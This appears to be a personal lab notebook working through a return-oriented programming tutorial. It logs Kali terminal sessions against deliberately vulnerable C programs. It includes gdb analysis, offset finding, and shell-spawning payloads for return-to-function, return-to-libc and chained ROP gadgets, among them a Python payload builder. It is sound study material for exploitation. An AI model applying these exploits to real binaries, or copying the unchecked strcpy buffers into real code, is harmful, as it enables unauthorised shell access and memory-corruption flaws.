https://codearcana.com/posts/2013/05/28/introduction-to-return-oriented-programming-rop.html#fnref-2

cat a.c
void not_called() {
    printf("Enjoy your shell!\n");
    system("/bin/bash");
}

void vulnerable_function(char* string) {
    char buffer[100];
    strcpy(buffer, string);
}

int main(int argc, char** argv) {
    vulnerable_function(argv[1]);
    return 0;
}

$ gcc -m32 a.c -o a.out
┌──(kali㉿kali)-[~/rop]
└─$ file a    
a: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=413a1521d0baea552a59d716a99ba54257571361, for GNU/Linux 3.2.0, not stripped
┌──(kali㉿kali)-[~/rop]
└─$ checksec a.out 
[*] '/home/kali/rop/a.out'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      PIE enabled

┌──(kali㉿kali)-[~/rop]
└─$ ./a.out $(cyclic 200)
zsh: segmentation fault  ./a.out $(cyclic 200)
                                                                                                                            
┌──(kali㉿kali)-[~/rop]
└─$ sudo dmesg |tail -n 2
[sudo] password for kali: 

[118822.709382] a.out[993030]: segfault at 62616164 ip 0000000062616164 sp 00000000ffffcf70 error 14 in libc.so.6[f7c00000+22000] likely on CPU 1 (core 1, socket 0)
[118822.709618] Code: Unable to access opcode bytes at 0x6261613a.
                                                                                                                                                                                                                                                  
┌──(kali㉿kali)-[~/rop]
└─$ cyclic -l 0x62616164
112
┌──(kali㉿kali)-[~/rop]
└─$ gdb -q a.out
Reading symbols from a.out...
(No debugging symbols found in a.out)
gdb-peda$ disas vulnerable_function 
Dump of assembler code for function vulnerable_function:
   0x000011e9 <+0>:     push   ebp
   0x000011ea <+1>:     mov    ebp,esp
   0x000011ec <+3>:     push   ebx
   0x000011ed <+4>:     sub    esp,0x74
   0x000011f0 <+7>:     call   0x1252 <__x86.get_pc_thunk.ax>
   0x000011f5 <+12>:    add    eax,0x2dff
   0x000011fa <+17>:    sub    esp,0x8
   0x000011fd <+20>:    push   DWORD PTR [ebp+0x8]
   0x00001200 <+23>:    lea    edx,[ebp-0x6c]
   0x00001203 <+26>:    push   edx
   0x00001204 <+27>:    mov    ebx,eax
   0x00001206 <+29>:    call   0x1040 <strcpy@plt>
   0x0000120b <+34>:    add    esp,0x10
   0x0000120e <+37>:    nop
   0x0000120f <+38>:    mov    ebx,DWORD PTR [ebp-0x4]
   0x00001212 <+41>:    leave
   0x00001213 <+42>:    ret
End of assembler dump.
gdb-peda$ p not_called 
$1 = {<text variable, no debug info>} 0x11ad <not_called>
gdb-peda$ 

$ ./a.out "$(python2 -c 'print "A"*0x6c + "BBBB" + "\xad\x11\x00\x00"')"
Enjoy your shell!
$ ./a.out "$(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\xad\x11\x00\x00")')"
┌──(kali㉿kali)-[~/rop]
└─$ ./a.out "$(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\xad\x11\x00\x00")')"
zsh: segmentation fault  ./a.out 
                                                                                                                            
┌──(kali㉿kali)-[~/rop]
└─$ ./a.out "$(python2 -c 'print "A"*0x6c + "BBBB" + "\xad\x11\x00\x00"')"                                
zsh: segmentation fault  ./a.out "$(python2 -c 'print "A"*0x6c + "BBBB" + "\xad\x11\x00\x00"')"

Disable PIE mode to make 32-bit absolute addressing work

$gcc -fno-pie -no-pie -m32 a.c -o a.out
┌──(kali㉿kali)-[~/rop]
└─$ file a    
a: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=413a1521d0baea552a59d716a99ba54257571361, for GNU/Linux 3.2.0, not stripped
                                                                                                                            
┌──(kali㉿kali)-[~/rop]
└─$ checksec a     
[*] '/home/kali/rop/a'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)

┌──(kali㉿kali)-[~/rop]
└─$ gdb -q a                          
Reading symbols from a...
(No debugging symbols found in a)
gdb-peda$ disas main
Dump of assembler code for function main:
   0x080491ba <+0>:     lea    ecx,[esp+0x4]
   0x080491be <+4>:     and    esp,0xfffffff0
   0x080491c1 <+7>:     push   DWORD PTR [ecx-0x4]
   0x080491c4 <+10>:    push   ebp
   0x080491c5 <+11>:    mov    ebp,esp
   0x080491c7 <+13>:    push   ecx
   0x080491c8 <+14>:    sub    esp,0x4
   0x080491cb <+17>:    mov    eax,ecx
   0x080491cd <+19>:    mov    eax,DWORD PTR [eax+0x4]
   0x080491d0 <+22>:    add    eax,0x4
   0x080491d3 <+25>:    mov    eax,DWORD PTR [eax]
   0x080491d5 <+27>:    sub    esp,0xc
   0x080491d8 <+30>:    push   eax
   0x080491d9 <+31>:    call   0x804919f <vulnerable_function>
   0x080491de <+36>:    add    esp,0x10
   0x080491e1 <+39>:    mov    eax,0x0
   0x080491e6 <+44>:    mov    ecx,DWORD PTR [ebp-0x4]
   0x080491e9 <+47>:    leave
   0x080491ea <+48>:    lea    esp,[ecx-0x4]
   0x080491ed <+51>:    ret
End of assembler dump.
gdb-peda$ print not_called 
$1 = {<text variable, no debug info>} 0x8049176 <not_called>
gdb-peda$ 

$ ./a "$(python2 -c 'print "A"*0x6c + "BBBB" + "\x76\x91\x04\x08"')"
Enjoy your shell!
$ ./a "$(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\x76\x91\x04\x08")')"
┌──(kali㉿kali)-[~/rop]
└─$ ./a "$(python2 -c 'print "A"*0x6c + "BBBB" + "\x76\x91\x04\x08"')"
Enjoy your shell!
┌──(kali㉿kali)-[~/rop]
└─$ $ ./a "$(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\x76\x91\x04\x08")')"                    
$: command not found

┌──(kali㉿kali)-[~/rop]
└─$ ./a "$(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\x76\x91\x04\x08")')"                    
Enjoy your shell!

Calling arguments(direct call system("/bin/sh"))

char* not_used = "/bin/sh";

void not_called() {
    printf("Not quite a shell...\n");
    system("/bin/date");
}

void vulnerable_function(char* string) {
    char buffer[100];
    strcpy(buffer, string);
}

int main(int argc, char** argv) {
    vulnerable_function(argv[1]);
    return 0;
}

┌──(kali㉿kali)-[~/rop]
└─$ gcc -m32 -fno-pie -no-pie b.c -o b

┌──(kali㉿kali)-[~/rop]
└─$ gdb -q b
Reading symbols from b...
(No debugging symbols found in b)
gdb-peda$ print 'system@plt'
$1 = {<text variable, no debug info>} 0x8049060 <system@plt>
gdb-peda$ print (char*)not_used
$2 = 0x804a008 "/bin/sh"
gdb-peda$ 

./b.out "$(python2 -c 'print "A"*0x6c + "BBBB" + "\x60\x90\x04\x08" + "CCCC" + "\x08\xa0\x04\x08"')"
┌──(kali㉿kali)-[~/rop]
└─$ ./b "$(python2 -c 'print "A"*0x6c + "BBBB" + "\x60\x90\x04\x08" + "CCCC" + "\x08\xa0\x04\x08"')"                    
$ id
gdb-peda$ ropgadget
ret = 0x804900a
popret = 0x804901e
addesp_12 = 0x804901b
addesp_16 = 0x80490e2
./b.out "$(python -c 'import sys; sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\x60\x90\x04\x08" + b"\x1e\x90\x04\x08" + b"\x08\xa0\x04\x08")')"
┌──(kali㉿kali)-[~/rop]
└─$ ./b "$(python -c 'import sys; sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\x60\x90\x04\x08" + b"\x1e\x90\x04\x08" + b"\x08\xa0\x04\x08")')"
$ 

Return to libc
┌──(kali㉿kali)-[~/rop]
└─$ gdb -q a    
Reading symbols from a...
(No debugging symbols found in a)
gdb-peda$ b* main
Breakpoint 1 at 0x80491ba
gdb-peda$ r
Starting program: /home/kali/rop/a 
Breakpoint 1, 0x080491ba in main ()
gdb-peda$ print system
$1 = {<text variable, no debug info>} 0xf7c4c7b0 <system>
gdb-peda$ find /bin/sh
Searching for '/bin/sh' in: None ranges
Found 1 results, display max 1 items:
libc.so.6 : 0xf7db5faa ("/bin/sh")
gdb-peda$ 

ulimit -s unlimited lets the stack grow unlimited
./a "$(python2 -c 'print "A"*0x6c + "BBBB" + "\xb0\xc7\xc4\xf7" + "CCCC" + "\xaa\x5f\xdb\xf7"')"
┌──(kali㉿kali)-[~/rop]
└─$ ./a "$(python2 -c 'print "A"*0x6c + "BBBB" + "\xb0\xc7\xc4\xf7" + "CCCC" + "\xaa\x5f\xdb\xf7"')"                        
$
./a "$(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\xb0\xc7\xc4\xf7" + b"CCCC" + b"\xaa\x5f\xdb\xf7")')"
┌──(kali㉿kali)-[~/rop]
└─$ ./a "$(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\xb0\xc7\xc4\xf7" + b"CCCC" + b"\xaa\x5f\xdb\xf7")')"
$ 

Chaining functions
$ cat c.c
char string[100];

void exec_string() {
    system(string);
}

void add_bin(int magic) {
    if (magic == 0xdeadbeef) {
        strcat(string, "/bin");
    }
}

void add_sh(int magic1, int magic2) {
    if (magic1 == 0xcafebabe && magic2 == 0x0badf00d) {
        strcat(string, "/sh");
    }
}

void vulnerable_function(char* string) {
    char buffer[100];
    strcpy(buffer, string);
}

int main(int argc, char** argv) {
    string[0] = 0;
    vulnerable_function(argv[1]);
    return 0;
}
the goal is to call add_bin, then add_sh, then exec_string. 
┌──(kali㉿kali)-[~/rop]
└─$ gcc -m32 -fno-pie -no-pie c.c -o c
┌──(kali㉿kali)-[~/rop]
└─$ file c                                                                                                                  
c: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=3e7178ee0e5ed50cd8c956dff7312df28a86ec34, for GNU/Linux 3.2.0, not stripped

┌──(kali㉿kali)-[~/rop]
└─$ checksec c                                                                                                              
[*] '/home/kali/rop/c'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
 
┌──(kali㉿kali)-[~/rop]
└─$     
| <address of exec_string>     |
| 0x0badf00d                   |
| 0xcafebabe                   |
| <address of pop; pop; ret>   |
| <address of add_sh>          |
| 0xdeadbeef                   |
| <address of pop; ret>        |
| <address of add_bin>         |
| 0x42424242 (fake saved %ebp) |
| 0x41414141 ...               |
|   ... (0x6c bytes of 'A's)   |
|   ... 0x41414141             |

┌──(kali㉿kali)-[~/rop]
└─$ gdb -q c
Reading symbols from c...
(No debugging symbols found in c)
gdb-peda$ b *main
Breakpoint 1 at 0x8049211
gdb-peda$ r
Starting program: /home/kali/rop/c 

gdb-peda$ ropgadget
ret = 0x804900a
popret = 0x804901e
addesp_12 = 0x804901b
addesp_16 = 0x80490e2
gdb-peda$ p add_sh
$1 = {<text variable, no debug info>} 0x80491c0 <add_sh>
gdb-peda$ p add_bin
$2 = {<text variable, no debug info>} 0x804918f <add_bin>
gdb-peda$ p exec_string
$3 = {<text variable, no debug info>} 0x8049176 <exec_string>
gdb-peda$ 
gdb-peda$ vmmap
Start      End        Perm      Name
0x08048000 0x08049000 r--p      /home/kali/rop/c
0x08049000 0x0804a000 r-xp      /home/kali/rop/c
0x0804a000 0x0804b000 r--p      /home/kali/rop/c
0x0804b000 0x0804c000 r--p      /home/kali/rop/c
0x0804c000 0x0804d000 rw-p      /home/kali/rop/c
0xf7c00000 0xf7c22000 r--p      /usr/lib32/libc.so.6
0xf7c22000 0xf7d9b000 r-xp      /usr/lib32/libc.so.6
0xf7d9b000 0xf7e1b000 r--p      /usr/lib32/libc.so.6
0xf7e1b000 0xf7e1d000 r--p      /usr/lib32/libc.so.6
0xf7e1d000 0xf7e1e000 rw-p      /usr/lib32/libc.so.6
0xf7e1e000 0xf7e28000 rw-p      mapped
0xf7fc1000 0xf7fc3000 rw-p      mapped
0xf7fc3000 0xf7fc7000 r--p      [vvar]
0xf7fc7000 0xf7fc9000 r-xp      [vdso]
0xf7fc9000 0xf7fca000 r--p      /usr/lib32/ld-linux.so.2
0xf7fca000 0xf7fed000 r-xp      /usr/lib32/ld-linux.so.2
0xf7fed000 0xf7ffb000 r--p      /usr/lib32/ld-linux.so.2
0xf7ffb000 0xf7ffd000 r--p      /usr/lib32/ld-linux.so.2
0xf7ffd000 0xf7ffe000 rw-p      /usr/lib32/ld-linux.so.2
0xfffdd000 0xffffe000 rw-p      [stack]
gdb-peda$ ropgadget /usr/lib32/libc.so.6
ret = 0xf7c230aa
addesp_4 = 0xf7c243bb
popret = 0xf7c231f5
pop2ret = 0xf7c231f4
pop3ret = 0xf7c2352b
pop4ret = 0xf7c237df
addesp_8 = 0xf7c37ad5
addesp_12 = 0xf7c23de2

$ cat c.py
┌──(kali㉿kali)-[~/rop]
└─$ cat c.py                                                                                                                
#!/usr/bin/env python
import sys
import os
import struct

# These values were found with `objdump -d a.out`.
pop_ret = 0x804901e
pop_pop_ret = 0xf7c231f4
exec_string = 0x8049176
add_bin = 0x804918f
add_sh = 0x80491c0

# First, the buffer overflow.
payload =  b"A"*0x6c
payload += b"BBBB"

# The add_bin(0xdeadbeef) gadget.
payload += struct.pack("I", add_bin)
payload += struct.pack("I", pop_ret)
payload += struct.pack("I", 0xdeadbeef)

# The add_sh(0xcafebabe, 0x0badf00d) gadget.
payload += struct.pack("I", add_sh)
payload += struct.pack("I", pop_pop_ret)
payload += struct.pack("I", 0xcafebabe)
payload += struct.pack("I", 0xbadf00d)

# Our final destination.
payload += struct.pack("I", exec_string)

sys.stdout.buffer.write(payload)

# not work 
#print(payload) 
#os.system("./c \"%s\"" % payload)

┌──(kali㉿kali)-[~/rop]
└─$ ./c $(./c.py)                                                                                                          
$

┌──(kali㉿kali)-[~/rop]
└─$ ./c $(./c.py)                                                                                                          
$

Circumvent for bash to drop privileges
┌──(kali㉿kali)-[~/rop]
└─$ cat d.c                                                                                                                
#include <unistd.h>

void vulnerable_read() {
    char buffer[100];
    read(STDIN_FILENO, buffer, 200);
}

int main(int argc, char** argv) {
    vulnerable_read();
    return 0;
}

┌──(kali㉿kali)-[~/rop]
└─$ gdb -q d                                                                                                                
Reading symbols from d...
(No debugging symbols found in d)
gdb-peda$ b* main
Breakpoint 1 at 0x8049175
gdb-peda$ r
Starting program: /home/kali/rop/d 
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".
Warning: 'set logging off', an alias for the command 'set logging enabled', is deprecated.
Use 'set logging enabled off'.

Warning: 'set logging on', an alias for the command 'set logging enabled', is deprecated.
Use 'set logging enabled on'.

[----------------------------------registers-----------------------------------]
EAX: 0x8049175 (<main>: push   ebp)
EBX: 0xf7e1cff4 --> 0x21cd8c 
ECX: 0x2a5f15a8 
EDX: 0xffffd060 --> 0xf7e1cff4 --> 0x21cd8c 
ESI: 0x804bf04 --> 0x8049120 (<__do_global_dtors_aux>:  endbr32)
EDI: 0xf7ffcb80 --> 0x0 
EBP: 0x0 
ESP: 0xffffd03c --> 0xf7c23295 (add    esp,0x10)
EIP: 0x8049175 (<main>: push   ebp)
EFLAGS: 0x246 (carry PARITY adjust ZERO sign trap INTERRUPT direction overflow)
[-------------------------------------code-------------------------------------]
   0x8049172 <vulnerable_read+28>:      nop
   0x8049173 <vulnerable_read+29>:      leave
   0x8049174 <vulnerable_read+30>:      ret
=> 0x8049175 <main>:    push   ebp
   0x8049176 <main+1>:  mov    ebp,esp
   0x8049178 <main+3>:  and    esp,0xfffffff0
   0x804917b <main+6>:  call   0x8049156 <vulnerable_read>
   0x8049180 <main+11>: mov    eax,0x0
[------------------------------------stack-------------------------------------]
0000| 0xffffd03c --> 0xf7c23295 (add    esp,0x10)
0004| 0xffffd040 --> 0x1 
0008| 0xffffd044 --> 0xffffd0f4 --> 0xffffd2be ("/home/kali/rop/d")
0012| 0xffffd048 --> 0xffffd0fc --> 0xffffd2cf ("SHELL=/usr/bin/zsh")
0016| 0xffffd04c --> 0xffffd060 --> 0xf7e1cff4 --> 0x21cd8c 
0020| 0xffffd050 --> 0xf7e1cff4 --> 0x21cd8c 
0024| 0xffffd054 --> 0x8049175 (<main>: push   ebp)
0028| 0xffffd058 --> 0x1 
[------------------------------------------------------------------------------]
Legend: code, data, rodata, value

Breakpoint 1, 0x08049175 in main ()
gdb-peda$ p execlp
$1 = {<text variable, no debug info>} 0xf7ce00e0 <execlp>
gdb-peda$ x/s main
0x8049175 <main>:       "U\211\345\203\344\360\350\326\377\377\377\270"
gdb-peda$ 

| 0x0 (NULL)                              |
| 0x80483fa <address of the weird string> |
| 0x80483fa <address of the weird string> |
| 0xf7ce00e0 <address of execlp>          |
| 0x42424242 <fake old %ebp>              |
| 0x41414141 ...                          |
|   ... (0x6c bytes of 'A's)              |
|   ... 0x41414141                        |

$ cat <(python2 -c 'print "A"*0x6c + "BBBB" + "\xe0\x00\xce\xf7" + "\xfa\x83\x04\x08"*2 + "\x00\x00\x00\x00"') - | ./d

$ cat <(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\xe0\x00\xce\xf7" + b"\xfa\x83\x04\x08"*2 + b"\x00\x00\x00\x00")') - | strace ./d

#cat <(echo ls) - | bash. #keep 